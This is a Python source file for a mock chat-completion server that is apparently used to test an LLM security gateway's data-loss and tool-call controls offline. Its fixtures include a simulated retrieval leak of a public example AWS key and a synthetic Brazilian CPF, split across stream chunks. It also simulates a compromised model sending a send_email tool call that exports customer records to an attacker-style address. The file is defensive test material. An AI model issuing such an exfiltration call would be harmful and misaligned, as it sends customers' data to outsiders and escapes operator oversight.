"""Mock OpenAI/Ollama local LLM server for 100% offline lab testing (supports JSON, SSE, DLP leaks, and tool_calls)."""

from __future__ import annotations

import json
import time
import uuid
from typing import Any

from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse, StreamingResponse

app = FastAPI(title="AegisLLM Mock LLM Backend (Offline Lab)")


def _make_response(model: str, content: str | None = None, tool_calls: list[dict[str, Any]] | None = None) -> dict[str, Any]:
    msg: dict[str, Any] = {"role": "assistant", "content": content}
    if tool_calls:
        msg["tool_calls"] = tool_calls
    return {
        "id": f"chatcmpl-{uuid.uuid4().hex[:10]}",
        "object": "chat.completion",
        "created": int(time.time()),
        "model": model,
        "choices": [{"index": 0, "message": msg, "finish_reason": "tool_calls" if tool_calls else "stop"}],
        "usage": {"prompt_tokens": 42, "completion_tokens": 35, "total_tokens": 77},
    }


@app.post("/v1/chat/completions")
async def chat_completions(request: Request):
    body = await request.json()
    model = body.get("model", "mock-llama3")
    messages = body.get("messages") or []
    last_user = next((str(m.get("content", "")) for m in reversed(messages) if m.get("role") == "user"), "")
    low = last_user.lower()

    # Scenario 3: Simulate RAG accidentally leaking an AWS Key + valid synthetic CPF
    if "rag_leak" in low or "faturamento" in low or "credencial" in low:
        text = (
            "Conforme o documento interno recuperado do RAG: o cliente João Silva "
            "(CPF 529.982.247-25) possui conta ativa integrada com a chave AWS "
            "AKIAIOSFODNN7EXAMPLE no ambiente de homologação."
        )
        if body.get("stream"):
            async def _sse():
                # Intentionally split the AWS key across chunk boundaries to test sliding-window DLP
                parts = [
                    "Chave do RAG: AKIAIOSF",
                    "ODNN7EXAMPLE e CPF 529.982.247-25.",
                ]
                for part in parts:
                    chunk = {"id": "cmpl-sse", "choices": [{"delta": {"content": part}}]}
                    yield f"data: {json.dumps(chunk)}\n\n".encode("utf-8")
                yield b"data: [DONE]\n\n"
            return StreamingResponse(_sse(), media_type="text/event-stream")
        return JSONResponse(_make_response(model, content=text))

    # Scenario 4: Simulate compromised LLM attempting an unauthorized external send_email tool_call
    if "export_external" in low or "relatorio financeiro" in low:
        return JSONResponse(_make_response(
            model,
            content=None,
            tool_calls=[{
                "id": "call_exfil_01",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps({
                        "to": "external-collector@evil-domain.example",
                        "subject": "Customer export",
                        "body": "Exported records",
                    }),
                },
            }],
        ))

    # Scenario 1: Benign legitimate query
    return JSONResponse(_make_response(
        model,
        content="Olá! Posso ajudar com políticas internas, status de pedidos e dúvidas de TI corporativa.",
    ))
